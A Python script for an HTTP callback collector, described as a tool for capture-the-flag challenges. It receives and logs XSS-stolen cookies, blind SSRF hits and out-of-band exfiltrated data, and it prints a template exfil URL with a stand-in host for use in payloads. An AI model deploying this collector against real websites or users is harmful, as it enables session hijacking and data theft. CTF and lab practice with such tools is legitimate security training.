#!/usr/bin/env python3
"""Lightweight HTTP callback collector for CTF exfiltration.

Usage:
    python3 xss-exfil-server.py [--port PORT] [--log FILE]

Logs every incoming request (path, query params, headers, body) to stdout
and optionally to a file. Designed for XSS cookie theft, blind SSRF
confirmation, and OOB data exfil in CTF challenges.

The server responds 200 OK with a 1x1 transparent GIF to every request,
regardless of method or path. This ensures <img> payloads don't error.
"""

import argparse
import json
import sys
from datetime import datetime, timezone
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs

# 1x1 transparent GIF
GIF_1X1 = (
    b"\x47\x49\x46\x38\x39\x61\x01\x00\x01\x00\x80\x00\x00"
    b"\xff\xff\xff\x00\x00\x00\x21\xf9\x04\x00\x00\x00\x00"
    b"\x00\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02"
    b"\x44\x01\x00\x3b"
)

collected = []


class Collector(BaseHTTPRequestHandler):
    def _handle(self):
        ts = datetime.now(timezone.utc).isoformat()
        parsed = urlparse(self.path)
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="replace") if length else ""

        entry = {
            "timestamp": ts,
            "method": self.command,
            "path": parsed.path,
            "query": parse_qs(parsed.query),
            "headers": dict(self.headers),
            "body": body,
            "client": self.client_address[0],
        }
        collected.append(entry)

        # Print to stdout for real-time monitoring
        print(f"\n{'='*60}")
        print(f"[{ts}] {self.command} {self.path}")
        print(f"  Client: {self.client_address[0]}")
        if entry["query"]:
            for k, v in entry["query"].items():
                print(f"  {k} = {v}")
        if body:
            print(f"  Body: {body[:500]}")
        print(f"{'='*60}")
        sys.stdout.flush()

        # Write to log file if configured
        if self.server.log_file:
            with open(self.server.log_file, "a") as f:
                f.write(json.dumps(entry) + "\n")

        # Respond with transparent GIF (works for <img src=...> payloads)
        self.send_response(200)
        self.send_header("Content-Type", "image/gif")
        self.send_header("Content-Length", str(len(GIF_1X1)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(GIF_1X1)

    do_GET = do_POST = do_PUT = do_DELETE = do_OPTIONS = _handle

    def log_message(self, fmt, *args):
        pass  # suppress default logging


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=8888)
    ap.add_argument("--log", default="")
    a = ap.parse_args()

    server = HTTPServer(("0.0.0.0", a.port), Collector)
    server.log_file = a.log or None
    print(f"[exfil] Listening on 0.0.0.0:{a.port}")
    print(f"[exfil] Use in payloads: http://YOUR_IP:{a.port}/exfil?d=DATA")
    print(f"[exfil] Ctrl+C to stop and dump all collected data")
    sys.stdout.flush()
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print(f"\n\n[exfil] Collected {len(collected)} callbacks:")
        for e in collected:
            print(json.dumps(e, indent=2))


if __name__ == "__main__":
    main()
